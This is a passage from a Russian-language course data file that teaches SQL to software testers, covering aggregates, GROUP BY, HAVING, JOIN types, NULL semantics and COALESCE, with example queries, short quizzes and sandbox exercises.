                  type: 'code',
                  lang: 'sql',
                  caption: 'DISTINCT — уникальные значения',
                  code: `-- Уникальные статусы заказов (какие вообще бывают)
SELECT DISTINCT status FROM orders;

-- Уникальные категории товаров
SELECT DISTINCT category FROM products;

-- Уникальные пары (для проверки дублей)
SELECT DISTINCT user_id, status FROM orders;`,
                },
                { type: 'note', text: 'ORDER BY — критичен для LIMIT. Без него СУБД может вернуть любые 10 строк, и результат будет «плавать» между запусками. Всегда сортируйте, если ограничиваете.' },
                {
                  type: 'h3',
                  text: 'Детерминированная сортировка и устойчивая пагинация',
                },
                {
                  type: 'p',
                  text: 'Сортировка по неключевому полю нестабильна: при одинаковых created_at СУБД вправе вернуть любой порядок, а LIMIT/OFFSET между страницами может продублировать или потерять строку. Для теста это флак, для пользователя — пропавший заказ. Лечится третьим, уникальным полем в ORDER BY. OFFSET стоит O(N): тысячная страница прочитает и выбросит 20 000 строк, а keyset этого не делает — но требует уникальной сортировки и индекса под неё.',
                },
                {
                  type: 'code',
                  caption: 'Стабильный порядок и keyset-пагинация',
                  lang: 'sql',
                  code: '-- tie-breaker: id делает порядок однозначным\nSELECT id, created_at\nFROM orders\nORDER BY created_at DESC, id DESC\nLIMIT 20;\n\n-- keyset вместо OFFSET: страницы не «съезжают» при вставках\nSELECT id, created_at\nFROM orders\nWHERE (created_at, id) < (\'2025-03-01 10:00\', 900)\nORDER BY created_at DESC, id DESC\nLIMIT 20;',
                },
                {
                  type: 'note',
                  text: 'DISTINCT считает NULL одним значением, поэтому SELECT DISTINCT user_id вернёт одну NULL-строку. DISTINCT ON (PostgreSQL) требует, чтобы ORDER BY начинался с тех же колонок, иначе выбор строки из группы не определён.',
                },
              ],
            },
            {
              id: 'qa-l30-s4',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'fill',
                question: 'Какой оператор использовать, чтобы найти строки, где user_id равно NULL? (напишите только оператор)',
                accepted: ['IS NULL', 'is null', 'is  null'],
                placeholder: 'оператор',
                hint: 'Не =, а два слова через пробел',
                explanation:
                  'WHERE user_id IS NULL. Через = NULL сравнивать нельзя: user_id = NULL вернёт NULL, а не true. IS NULL и IS NOT NULL — единственный корректный способ.',
              },
            },
            {
              id: 'qa-l30-s5',
              title: 'Проверь себя: операторы WHERE',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте оператор и его назначение',
                pairs: [
                  { left: 'IN (1, 2, 3)', right: 'Значение равно одному из списка' },
                  { left: 'BETWEEN 10 AND 20', right: 'Значение в диапазоне включительно' },
                  { left: "LIKE 'Ан%'", right: 'Начинается на «Ан»' },
                  { left: 'IS NULL', right: 'Значение отсутствует (NULL)' },
                ],
                explanation:
                  'IN — список, BETWEEN — диапазон, LIKE — шаблон, IS NULL — проверка на NULL. Ещё: NOT IN — исключить список, IS NOT NULL — значение есть, LIKE \'%x\' — содержит x в конце.',
              },
            },
          ],
        },
        {
          id: 'qa-l31',
          title: 'Агрегаты, GROUP BY, HAVING',
          minutes: 30,
          steps: [
            {
              id: 'qa-l31-s1',
              title: 'Пять агрегатных функций',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Агрегаты сворачивают много строк в одно значение. Это половина всех запросов тестировщика: «сколько», «сумма», «среднее», «максимум».' },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'COUNT, SUM, AVG, MIN, MAX',
                  code: `-- Сколько всего пользователей
SELECT COUNT(*) FROM users;

-- Сколько заказов в статусе paid
SELECT COUNT(*) FROM orders WHERE status = 'paid';

-- Сумма всех оплаченных заказов
SELECT SUM(total) FROM orders WHERE status = 'paid';

-- Средний чек
SELECT AVG(total) FROM orders WHERE status = 'paid';

-- Самый дорогой и самый дешёвый заказ
SELECT MIN(total), MAX(total) FROM orders;

-- Всё вместе в одном запросе
SELECT
    COUNT(*)      AS orders_count,
    SUM(total)    AS total_revenue,
    AVG(total)    AS avg_check,
    MIN(total)    AS min_order,
    MAX(total)    AS max_order
FROM orders
WHERE status = 'paid';`,
                },
                { type: 'note', text: 'COUNT(*) считает все строки. COUNT(column) — только не-NULL значения этого столбца. COUNT(DISTINCT column) — уникальные. Разница критична: COUNT(email) не посчитает пользователей без email.' },
                {
                  type: 'h3',
                  text: 'Агрегат по пустому множеству — это NULL',
                },
                {
                  type: 'p',
                  text: 'COUNT возвращает 0, а SUM, AVG, MIN и MAX — NULL. Отсюда два класса багов: «пустой период» в отчёте и падение теста на None. В проверках это лечится COALESCE и явным ожиданием формы результата. И помните: AVG игнорирует NULL, поэтому «средний чек» по 100 строкам с 20 NULL — это сумма/80. В проверке фиксируйте, что именно считаете: среднее по всем строкам или по заполненным.',
                },
                {
                  type: 'code',
                  caption: 'Пустой результат и целочисленное деление',
                  lang: 'sql',
                  code: '-- COUNT = 0, SUM = NULL\nSELECT\n    COUNT(*)                AS cnt,       -- 0\n    SUM(total)              AS total,     -- NULL\n    COALESCE(SUM(total), 0) AS total_safe\nFROM orders\nWHERE status = \'nonexistent\';\n\n-- PostgreSQL: целочисленное деление не бросает исключение\nSELECT 1 / 2;             -- 0\nSELECT 1::numeric / 2;    -- 0.5\nSELECT SUM(rating) / COUNT(*) FROM reviews;  -- int / int = int',
                },
                {
                  type: 'note',
                  text: 'Деньги — numeric, не float: 0.1 + 0.2 в float не равно 0.3, и сверка суммы заказа может «не сойтись» на пустом месте. Проверяйте тип колонки, а не только значение.',
                },
              ],
            },
            {
              id: 'qa-l31-s2',
              title: 'GROUP BY: агрегаты по группам',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'GROUP BY группирует строки по значению колонки и применяет агрегат к каждой группе. «Сколько заказов у каждого пользователя», «выручка по месяцам», «средний чек по статусам».' },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'Сколько заказов у каждого пользователя',
                  code: `SELECT user_id, COUNT(*) AS order_count
FROM orders
GROUP BY user_id
ORDER BY order_count DESC;`,
                },
                { type: 'p', text: 'Правило: в SELECT при GROUP BY можно указывать только колонки из GROUP BY и агрегаты. Всё остальное — ошибка (или неопределённость в зависимости от СУБД).' },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'Сложнее: выручка и средний чек по статусам',
                  code: `SELECT
    status,
    COUNT(*)         AS orders_count,
    SUM(total)       AS revenue,
    ROUND(AVG(total), 2) AS avg_check
FROM orders
GROUP BY status
ORDER BY revenue DESC;`,
                },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'Группировка по двум полям',
                  code: `-- Сколько заказов по каждой паре (status, user_id)
SELECT status, user_id, COUNT(*)
FROM orders
GROUP BY status, user_id
ORDER BY status, user_id;`,
                },
                {
                  type: 'h3',
                  text: 'Оконные функции: агрегат без сворачивания строк',
                },
                {
                  type: 'p',
                  text: 'GROUP BY оставляет одну строку на группу, окно — все строки плюс агрегат. Для проверок это важно: одним запросом видно и заказ, и его долю в выручке пользователя, и ранг среди его заказов. Окно не сворачивает строки, поэтому им удобно искать аномалии: «доля заказа больше 80% выручки клиента», «ранг 1, но сумма ниже средней по группе».',
                },
                {
                  type: 'code',
                  caption: 'Доля и ранг заказа внутри пользователя',
                  lang: 'sql',
                  code: 'SELECT\n    id,\n    user_id,\n    total,\n    SUM(total) OVER (PARTITION BY user_id)                    AS user_revenue,\n    ROUND(100.0 * total / SUM(total) OVER (PARTITION BY user_id), 2) AS pct,\n    ROW_NUMBER() OVER (PARTITION BY user_id ORDER BY total DESC)      AS rn\nFROM orders\nWHERE status = \'paid\';',
                },
                {
                  type: 'note',
                  text: 'Оконная функция не заменяет GROUP BY и не комбинируется с ней в одном SELECT без причины: окно вычисляется после группировки и видит уже свёрнутые строки. Для «топ-1 на группу» берите ROW_NUMBER, а не GROUP BY + MAX. Если нужен только итог — GROUP BY экономнее; если итог и детали — окно.',
                },
              ],
            },
            {
              id: 'qa-l31-s3',
              title: 'HAVING: фильтр после группировки',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'WHERE фильтрует строки ДО группировки. HAVING — ПОСЛЕ. Если условие содержит агрегат (COUNT, SUM, AVG), его место — в HAVING.' },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'Пользователи с 5+ заказами',
                  code: `SELECT user_id, COUNT(*) AS order_count
FROM orders
GROUP BY user_id
HAVING COUNT(*) >= 5
ORDER BY order_count DESC;`,
                },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'WHERE и HAVING в одном запросе',
                  code: `-- Пользователи с 3+ оплаченными заказами
SELECT user_id, COUNT(*) AS paid_orders
FROM orders
WHERE status = 'paid'      -- сначала фильтр строк
GROUP BY user_id
HAVING COUNT(*) >= 3      -- потом фильтр групп
ORDER BY paid_orders DESC;`,
                },
                { type: 'note', text: 'Порядок выполнения: FROM → WHERE → GROUP BY → HAVING → SELECT → ORDER BY → LIMIT. Если попытаться использовать агрегат в WHERE — ошибка. Если колонку без агрегата в HAVING — тоже ошибка.' },
                {
                  type: 'h3',
                  text: 'HAVING как язык инвариантов',
                },
                {
                  type: 'p',
                  text: 'WHERE фильтрует строки до группировки, HAVING — группы после. Поэтому утверждение «сумма позиций не совпадает с итогом заказа» формулируется через HAVING: это свойство группы, а не отдельной строки. Такие запросы возвращают 0 строк, когда данные корректны. Уровень изоляции тоже влияет: в READ COMMITTED каждый оператор видит новый снимок, и пока запрос считает, данные могут измениться; для повторяемых проверок берите REPEATABLE READ.',
                },
                {
                  type: 'code',
                  caption: 'Инвариант: total заказа = сумма позиций',
                  lang: 'sql',
                  code: 'SELECT\n    o.id,\n    o.total,\n    SUM(oi.quantity * oi.price) AS items_total\nFROM orders o\nJOIN order_items oi ON oi.order_id = o.id\nGROUP BY o.id, o.total\nHAVING o.total <> SUM(oi.quantity * oi.price);\n-- 0 строк = инвариант выполнен; каждая строка = готовый баг-репорт',
                },
                {
                  type: 'note',
                  text: 'HAVING без GROUP BY допустим: вся таблица — одна группа. И не путайте фильтры: WHERE отсекает строки до подсчёта и меняет COUNT, HAVING — после. Один и тот же набор условий в разных местах даёт разные цифры.',
                },
              ],
            },
            {
              id: 'qa-l31-s4',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'В каком порядке выполняется запрос в SQL?',
                options: [
                  { id: 'a', text: 'SELECT → FROM → WHERE → GROUP BY → HAVING' },
                  { id: 'b', text: 'FROM → WHERE → GROUP BY → HAVING → SELECT' },
                  { id: 'c', text: 'WHERE → FROM → SELECT → GROUP BY → HAVING' },
                  { id: 'd', text: 'FROM → SELECT → WHERE → GROUP BY → HAVING' },
                ],
                correct: ['b'],
                explanation:
                  'Порядок: FROM → WHERE → GROUP BY → HAVING → SELECT → ORDER BY → LIMIT. Именно поэтому HAVING может содержать агрегаты (они уже вычислены), а WHERE — нет (агрегатов ещё нет).',
              },
            },
            {
              id: 'qa-l31-s5',
              title: 'Практика: GROUP BY + COUNT',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Группировка — стандартная задача тестировщика: «сколько заказов в каждом статусе», «сколько пользователей с каждым типом подписки». Проверьте на практике.' },
                {
                  type: 'sandbox',
                  sandbox: {
                    schema: `CREATE TABLE orders (id INTEGER, status TEXT, total INTEGER);
INSERT INTO orders VALUES
  (1, 'paid', 1000),
  (2, 'paid', 2000),
  (3, 'new', 500),
  (4, 'cancelled', 300),
  (5, 'paid', 1500);`,
                    task: 'Для каждого статуса посчитайте количество заказов (колонка `cnt`). Отсортируйте по `status`.',
                    solution: 'SELECT status, COUNT(*) AS cnt FROM orders GROUP BY status ORDER BY status;',
                    expected: {
                      columns: ['status', 'cnt'],
                      rows: [
                        ['cancelled', 1],
                        ['new', 1],
                        ['paid', 3],
                      ],
                      order: 'order',
                    },
                    hint: 'SELECT status, COUNT(*) AS cnt FROM orders GROUP BY status ORDER BY status',
                  },
                },
                { type: 'note', text: 'Для «суммы по группе» — SUM(total) вместо COUNT(*). Для «среднего» — AVG(total). Все агрегаты работают одинаково: разбить на группы через GROUP BY, потом посчитать.' },
                {
                  type: 'p',
                  text: 'Группировка в тестах отвечает на вопросы «сколько» и «нет ли лишнего». После миграции или заливки данных два запроса дают быстрый smoke: распределение по статусам и поиск значений вне ожидаемого множества.',
                },
                {
                  type: 'code',
                  caption: 'Smoke-проверка данных',
                  lang: 'sql',
                  code: '-- распределение: сразу видно перекос (99% cancelled — подозрительно)\nSELECT status, COUNT(*) AS cnt\nFROM orders\nGROUP BY status\nORDER BY cnt DESC;\n\n-- значения вне ожидаемого множества: должно быть 0 строк\nSELECT DISTINCT status\nFROM orders\nWHERE status NOT IN (\'new\', \'paid\', \'shipped\', \'cancelled\');',
                },
                {
                  type: 'note',
                  text: 'GROUP BY 1 — позиционная ссылка на первую колонку SELECT: удобно в разовых проверках, но хрупко при правках. COUNT(*) FILTER (WHERE ...) компактнее серии отдельных запросов и работает в PostgreSQL.',
                },
                {
                  type: 'p',
                  text: 'COUNT(*) возвращает bigint, и в Python это обычный int; а SUM(quantity) на пустом множестве — NULL. Если smoke-запрос должен всегда возвращать число, оборачивайте агрегат в COALESCE. И проверяйте тип: сравнение int с Decimal в тесте может неожиданно упасть на равенстве.',
                },
              ],
            },
          ],
        },
        {
          id: 'qa-l32',
          title: 'JOIN: соединение таблиц',
          minutes: 35,
          steps: [
            {
              id: 'qa-l32-s1',
              title: 'INNER JOIN: только совпадения',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'JOIN соединяет строки двух таблиц по условию. INNER JOIN оставляет только те строки, где есть совпадение с обеих сторон. Пользователь без заказов не попадёт в результат; заказ без пользователя — тоже.' },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'INNER JOIN: заказы с email пользователей',
                  code: `SELECT
    o.id        AS order_id,
    o.total,
    u.email     AS user_email
FROM orders o
JOIN users u ON u.id = o.user_id
WHERE o.status = 'paid';`,
                },
                {
                  type: 'list',
                  items: [
                    'JOIN = INNER JOIN (синонимы)',
                    'AS o / AS u — псевдонимы таблиц. Без них придётся писать orders.id, users.email',
                    'ON u.id = o.user_id — условие соединения',
                    'Условие соединения — это НЕ то же самое, что WHERE. Путаница — частая ошибка',
                  ],
                },
                {
                  type: 'h3',
                  text: 'Размножение строк: почему SUM после JOIN врёт',
                },
                {
                  type: 'p',
                  text: 'JOIN «один ко многим» размножает строки левой таблицы: заказ с двумя позициями даст две строки, а сумма по o.total посчитает его дважды. Это не ошибка SQL, а неверно выбранный уровень агрегации — и самая частая причина «странных» отчётов у тестировщика.',
                },
                {
                  type: 'code',
                  caption: 'Один и тот же SUM — три разных ответа',
                  lang: 'sql',
                  code: '-- Пользователь 42: 2 заказа по 1000, в каждом по 2 позиции\nSELECT\n    u.id,\n    SUM(o.total)          AS wrong,        -- 4000: каждый заказ посчитан дважды\n    SUM(DISTINCT o.total) AS still_wrong,  -- 1000: DISTINCT «схлопнул» одинаковые заказы\n    (SELECT SUM(total) FROM orders WHERE user_id = u.id) AS right  -- 2000\nFROM users u\nJOIN orders o      ON o.user_id = u.id\nJOIN order_items oi ON oi.order_id = o.id\nGROUP BY u.id;',
                },
                {
                  type: 'note',
                  text: 'Правило: агрегируйте на том уровне детализации, который нужен. Считать заказы — COUNT(DISTINCT o.id); считать выручку — подзапрос или отдельный CTE до JOIN с позициями. DISTINCT в SUM — почти всегда признак ошибки, а не решения. Сравните COUNT(*) и COUNT(DISTINCT o.id) на одном запросе: расхождение сразу показывает размножение строк.',
                },
              ],
            },
            {
              id: 'qa-l32-s2',
              title: 'LEFT JOIN: все из левой + совпадения из правой',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'LEFT JOIN сохраняет все строки левой (первой) таблицы. Если в правой нет совпадения — правая часть заполняется NULL. Это главный способ найти «чего не хватает»: пользователей без заказов, заказов без позиций, товаров без продаж.' },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'Пользователи без единого заказа',
                  code: `SELECT u.id, u.email
FROM users u
LEFT JOIN orders o ON o.user_id = u.id
WHERE o.id IS NULL;`,
                },
                { type: 'p', text: 'Логика: LEFT JOIN даёт всем пользователям хотя бы одну строку (даже без заказов). Если заказа нет, o.id = NULL. WHERE o.id IS NULL оставляет только таких. Это классический «anti-join».' },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'Заказы с количеством позиций (включая заказы без позиций)',
                  code: `SELECT
    o.id,
    o.total,
    COUNT(oi.id) AS items_count
FROM orders o
LEFT JOIN order_items oi ON oi.order_id = o.id
GROUP BY o.id, o.total
ORDER BY items_count ASC;`,
                },
                { type: 'note', text: 'COUNT(oi.id), а не COUNT(*). COUNT(*) посчитает и заказы без позиций как «1» (потому что строка есть). COUNT(oi.id) считает только не-NULL, то есть реальные позиции.' },
                {
                  type: 'h3',
                  text: 'Условие в ON или в WHERE — это разные запросы',
                },
                {
                  type: 'code',
                  caption: 'Один фильтр, два результата',
                  lang: 'sql',
                  code: '-- A: фильтр в ON — LEFT JOIN остаётся LEFT\nSELECT u.id, o.id AS order_id\nFROM users u\nLEFT JOIN orders o\n       ON o.user_id = u.id\n      AND o.status = \'paid\';\n-- пользователь без оплаченных заказов остаётся, order_id = NULL\n\n-- B: фильтр в WHERE — LEFT JOIN вырождается в INNER\nSELECT u.id, o.id AS order_id\nFROM users u\nLEFT JOIN orders o ON o.user_id = u.id\nWHERE o.status = \'paid\';\n-- пользователи без оплаченных заказов ИСЧЕЗЛИ',
                },
                {
                  type: 'p',
                  text: 'Причина в порядке выполнения: ON применяется при соединении, WHERE — после. В варианте B у несовпавшей строки o.status = NULL, а NULL = \'paid\' даёт NULL, который WHERE не пропускает. Отчёт «активные клиенты» тихо теряет всех, у кого нет покупок, — и это баг отчёта, а не данных.',
                },
                {
                  type: 'note',
                  text: 'Ловушка ещё и в том, что на данных, где у всех пользователей есть оплаченный заказ, оба запроса дадут одинаковый результат. Поэтому проверяйте отчёт на пользователе без заказов — это обязательный тестовый кейс для любого LEFT JOIN-агрегата.',
                },
              ],
            },
            {
              id: 'qa-l32-s3',
              title: 'RIGHT, FULL и CROSS',
              type: 'theory',
              blocks: [
                {
                  type: 'table',
                  caption: 'Виды JOIN',
                  head: ['Тип', 'Что оставляет'],
                  rows: [
                    ['INNER JOIN', 'Только совпадения с обеих сторон'],
                    ['LEFT JOIN', 'Все из левой + совпадения из правой (NULL если нет)'],
                    ['RIGHT JOIN', 'Все из правой + совпадения из левой (NULL если нет)'],
                    ['FULL OUTER JOIN', 'Всё из обеих таблиц, где нет совпадений — NULL с одной стороны'],
                    ['CROSS JOIN', 'Декартово произведение: каждая строка с каждой'],
                  ],
                },
                { type: 'p', text: 'RIGHT JOIN используют редко: он эквивалентен LEFT JOIN с переставленными таблицами. FULL — когда нужно найти разрывы в обе стороны. CROSS — для генерации всех комбинаций (например, всех пар «товар × размер»).' },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'FULL OUTER: заказы без пользователей + пользователи без заказов',
                  code: `SELECT u.id AS user_id, o.id AS order_id
FROM users u
FULL OUTER JOIN orders o ON o.user_id = u.id
WHERE u.id IS NULL OR o.id IS NULL;`,
                },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'Три таблицы в одном запросе',
                  code: `SELECT
    o.id            AS order_id,
    u.email,
    p.name          AS product,
    oi.quantity,
    oi.price
FROM orders o
JOIN users u        ON u.id = o.user_id
JOIN order_items oi ON oi.order_id = o.id
JOIN products p     ON p.id = oi.product_id
WHERE o.status = 'paid'
ORDER BY o.id;`,
                },
                { type: 'note', text: 'Чем больше JOIN-ов, тем важнее индексы на полях связи (user_id, order_id, product_id). Для тестировщика это не критично — запросы обычно на маленьких выборках. Но если запрос на проде «висит» — это первое, что стоит проверить через EXPLAIN.' },
                {
                  type: 'h3',
                  text: 'CROSS JOIN и generate_series: генерация тестовых данных',
                },
                {
                  type: 'code',
                  caption: 'Данные из ничего',
                  lang: 'sql',
                  code: '-- 100 тестовых пользователей с разными датами регистрации\nINSERT INTO users (email, name, created_at)\nSELECT\n    \'qa+\' || g || \'@example.com\',\n    \'QA User \' || g,\n    NOW() - (g || \' days\')::interval\nFROM generate_series(1, 100) AS g;\n\n-- матрица «товар × размер» для проверки каталога\nSELECT p.id, s.size\nFROM products p\nCROSS JOIN (VALUES (\'S\'), (\'M\'), (\'L\')) AS s(size);',
                },
                {
                  type: 'p',
                  text: 'CROSS JOIN редко нужен в проверках, зато отлично подходит для подготовки данных и матричного тестирования: все комбинации фильтров, все пары «товар × склад». FULL OUTER JOIN — инструмент сверки: например, сравнить строки старой и новой таблицы и найти расхождения в обе стороны. Сгенерированные данные сразу проверяйте на инварианты: даты в прошлом, email уникален, суммы положительны.',
                },
                {
                  type: 'note',
                  text: 'Не используйте NATURAL JOIN в тестах: он соединяет по всем одноимённым колонкам, включая created_at и id, и ломается при добавлении поля. Явный ON переживает миграции, NATURAL — нет.',
                },
              ],
            },
            {
              id: 'qa-l32-s4',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Какие задачи решает LEFT JOIN?',
                options: [
                  { id: 'a', text: 'Найти пользователей без заказов' },
                  { id: 'b', text: 'Показать всех пользователей, включая тех, у кого нет заказов' },
                  { id: 'c', text: 'Оставить только пользователей, у которых есть хотя бы один заказ' },
                  { id: 'd', text: 'Найти заказы, привязанные к удалённому пользователю' },
                ],
                correct: ['a', 'b', 'd'],
                explanation:
                  'LEFT JOIN сохраняет всех из левой таблицы. Отсюда три задачи: все пользователи + их заказы (b), найти без заказов через IS NULL (a), найти заказы с несуществующим user_id через перевёрнутый LEFT JOIN (d). Вариант C — это INNER JOIN.',
              },
            },
            {
              id: 'qa-l32-s5',
              title: 'Практика: LEFT JOIN + COUNT',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'Главная «фишка» LEFT JOIN в аналитике — посчитать что-то «включая нули». «Сколько заказов у каждого пользователя, включая тех, у кого их ноль». Ключевая деталь: `COUNT(o.id)`, а не `COUNT(*)`.' },
                {
                  type: 'sandbox',
                  sandbox: {
                    schema: `CREATE TABLE users (id INTEGER, email TEXT);
CREATE TABLE orders (id INTEGER, user_id INTEGER);
INSERT INTO users VALUES
  (1, 'a@x.com'),
  (2, 'b@x.com'),
  (3, 'c@x.com');
INSERT INTO orders VALUES
  (10, 1),
  (11, 1),
  (12, 2);`,
                    task: 'Выведите `id`, `email` каждого пользователя и количество его заказов (колонка `order_count`), ВКЛЮЧАЯ пользователей без заказов (у них 0). Отсортируйте по `id`.',
                    solution: `SELECT u.id, u.email, COUNT(o.id) AS order_count
FROM users u
LEFT JOIN orders o ON o.user_id = u.id
GROUP BY u.id, u.email
ORDER BY u.id;`,
                    expected: {
                      columns: ['id', 'email', 'order_count'],
                      rows: [
                        [1, 'a@x.com', 2],
                        [2, 'b@x.com', 1],
                        [3, 'c@x.com', 0],
                      ],
                      order: 'order',
                    },
                    hint: 'LEFT JOIN orders o ON o.user_id = u.id + COUNT(o.id) (НЕ COUNT(*)) + GROUP BY u.id, u.email',
                  },
                },
                { type: 'note', text: 'Если сделать COUNT(*), у пользователя без заказов получится 1 (LEFT JOIN даёт одну строку с NULL в правой части). COUNT(o.id) считает только не-NULL — реальные заказы, поэтому 0.' },
                {
                  type: 'p',
                  text: 'Один и тот же анти-join можно записать тремя способами. Если все три возвращают одинаковый набор — запрос, скорее всего, корректен; если наборы расходятся, вы нашли ошибку в собственном запросе ещё до того, как завели баг. Отдельный случай — nullable внешний ключ: строка с order_id = NULL не совпадёт ни с одним заказом, и LEFT JOIN + IS NULL даст ложное срабатывание.',
                },
                {
                  type: 'code',
                  caption: 'Три способа найти заказы без позиций',
                  lang: 'sql',
                  code: '-- 1. NOT EXISTS (обычно лучший план)\nSELECT o.id FROM orders o\nWHERE NOT EXISTS (\n    SELECT 1 FROM order_items oi WHERE oi.order_id = o.id\n);\n\n-- 2. LEFT JOIN + IS NULL (самый читаемый)\nSELECT o.id FROM orders o\nLEFT JOIN order_items oi ON oi.order_id = o.id\nWHERE oi.id IS NULL;\n\n-- 3. EXCEPT (множественная разница, убирает дубли)\nSELECT id FROM orders\nEXCEPT\nSELECT order_id FROM order_items;',
                },
                {
                  type: 'note',
                  text: 'EXCEPT требует совместимых типов и дедуплицирует результат, поэтому на заказах с несколькими позициями он ведёт себя иначе, чем первые два запроса. Для проверки «строк нет» это неважно, для проверки количества — важно. NOT EXISTS и LEFT JOIN обычно дают одинаковый план; EXCEPT — отдельный оператор и может читать таблицы дважды.',
                },
              ],
            },
          ],
        },
        {
          id: 'qa-l33',
          title: 'NULL и COALESCE',
          minutes: 25,
          steps: [
            {
              id: 'qa-l33-s1',
              title: 'Почему NULL — это не пустая строка',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'NULL — это «значение неизвестно». Не ноль, не пустая строка, не false. Любая операция с NULL даёт NULL: NULL + 5 = NULL, NULL = NULL → NULL (не true!), NULL || \'текст\' = NULL.' },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'NULL отравляет арифметику',
                  code: `SELECT 100 + NULL;         -- NULL, а не 100
SELECT NULL = NULL;        -- NULL (не true!)
SELECT NULL != NULL;       -- NULL
SELECT COALESCE(NULL, 0);  -- 0 (первое не-NULL)

-- В таблице:
SELECT id, total + bonus FROM orders;  -- если bonus IS NULL, total + bonus = NULL`,
                },
                { type: 'p', text: 'Это ловит тестировщиков и разработчиков на реальных багах: сумма заказа «исчезает», если у товара не указана скидка; средний чек занижается, потому что AVG игнорирует NULL-строки.' },
                { type: 'note', text: 'Агрегаты игнорируют NULL: SUM, AVG, MIN, MAX не считают NULL-строки. COUNT(*) считает все, COUNT(column) — только не-NULL. Это влияет на цифры в отчётах: AVG(total) при 100 строках с 20 NULL — это сумма / 80, а не / 100.' },
                {
                  type: 'h3',
                  text: 'Трёхзначная логика в таблице',
                },
                {
                  type: 'table',
                  caption: 'AND и OR с NULL: третье значение — «неизвестно»',
                  head: ['A', 'B', 'A AND B', 'A OR B', 'NOT A'],
                  rows: [
                    ['TRUE', 'NULL', 'NULL', 'TRUE', 'FALSE'],
                    ['FALSE', 'NULL', 'FALSE', 'NULL', 'TRUE'],
                    ['NULL', 'NULL', 'NULL', 'NULL', 'NULL'],
                    ['NULL', 'TRUE', 'NULL', 'TRUE', 'NULL'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Где NULL ломает проверку',
                  lang: 'sql',
                  code: '-- WHERE пропускает только TRUE: NULL и FALSE отбрасываются\nSELECT id FROM users WHERE deleted_at = NULL;   -- 0 строк, всегда\nSELECT id FROM users WHERE deleted_at IS NULL;  -- корректно\n\n-- NOT IN с NULL в подзапросе «отравляет» весь результат\nSELECT id FROM users\nWHERE id NOT IN (SELECT user_id FROM orders);\n-- если среди user_id есть NULL — вернётся 0 строк\n\n-- CHECK-ограничение пропускает NULL, если колонка nullable\nALTER TABLE orders\n  ADD CONSTRAINT total_positive CHECK (total > 0);\nINSERT INTO orders (id, total) VALUES (1, NULL);  -- пройдёт!',
                },
                {
                  type: 'note',
                  text: 'Для NULL-безопасного сравнения в PostgreSQL есть IS DISTINCT FROM (и IS NOT DISTINCT FROM). Оно ведёт себя как обычное =, но считает NULL равным NULL — удобно в запросах сверки «старое vs новое», где обе стороны могут быть пустыми.',
                },
              ],
            },
            {
              id: 'qa-l33-s2',
              title: 'COALESCE: первый не-NULL',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'COALESCE(a, b, c, ...) возвращает первое не-NULL значение из списка. Если все NULL — вернёт NULL. Это главный способ подставить «заглушку» вместо NULL.' },
                {
                  type: 'code',
                  lang: 'sql',
                  caption: 'Типичные применения',
                  code: `-- Заменить NULL на 0 в сумме
SELECT id, COALESCE(total, 0) AS total FROM orders;

-- Взять имя или email, если имени нет
SELECT COALESCE(name, email, 'без имени') AS display FROM users;

-- С безопасной арифметикой
SELECT total + COALESCE(bonus, 0) AS total_with_bonus
FROM orders;

-- Сложнее: приоритет источников
SELECT COALESCE(
    phone_mobile,
    phone_home,
    phone_work,
    'нет телефона'
) AS contact_phone
FROM users;`,
                },
                {
                  type: 'list',
                  items: [
                    'COALESCE работает во всех СУБД: PostgreSQL, MySQL, SQL Server, Oracle, SQLite',
                    'Принимает любое число аргументов (2 и больше)',
                    'Тип результата — «общий» тип всех аргументов: COALESCE(int, int) → int; COALESCE(int, text) → text',
                    'Все аргументы, кроме первого, вычисляются, только если нужно — ленивая семантика',
                  ],
                },
                {
                  type: 'p',
                  text: 'COALESCE особенно нужен рядом с агрегатами: SUM по пустому периоду возвращает NULL, а не 0. Отчёт, который на пустом дне показывает пустую ячейку вместо нуля, — типичный баг. Порядок аргументов задаёт приоритет, а тип результата приводится к общему типу всех аргументов. COALESCE(SUM(x), 0) и SUM(COALESCE(x, 0)) — разные вещи: первый лечит пустое множество, второй — NULL внутри строк и меняет среднее.',
                },
                {
                  type: 'code',
                  caption: 'Отчёт, который не падает на пустом периоде',
                  lang: 'sql',
                  code: 'SELECT\n    COALESCE(SUM(total), 0) AS revenue,\n    COUNT(*)                AS orders,     -- COUNT и так вернёт 0\n    COALESCE(AVG(total), 0) AS avg_check\nFROM orders\nWHERE created_at >= NOW() - INTERVAL \'1 day\'\n  AND status = \'paid\';\n\n-- Пустая строка — тоже «нет значения»\nSELECT COALESCE(NULLIF(phone, \'\'), email, \'нет контакта\') AS contact\nFROM users;',
                },
                {
                  type: 'note',
                  text: 'COALESCE в WHERE может убить индекс: WHERE COALESCE(status, \'new\') = \'paid\' не использует индекс по status, если нет функционального. Для фильтра оставляйте голую колонку, а COALESCE применяйте в SELECT.',
                },
              ],
            },
            {
              id: 'qa-l33-s3',
              title: 'Альтернативы и CASE',
              type: 'theory',
              blocks: [
                { type: 'p', text: 'COALESCE — универсальный, но в разных СУБД есть свои функции с двумя аргументами. И для условной логики (не просто «замена NULL») используется CASE.' },
                {
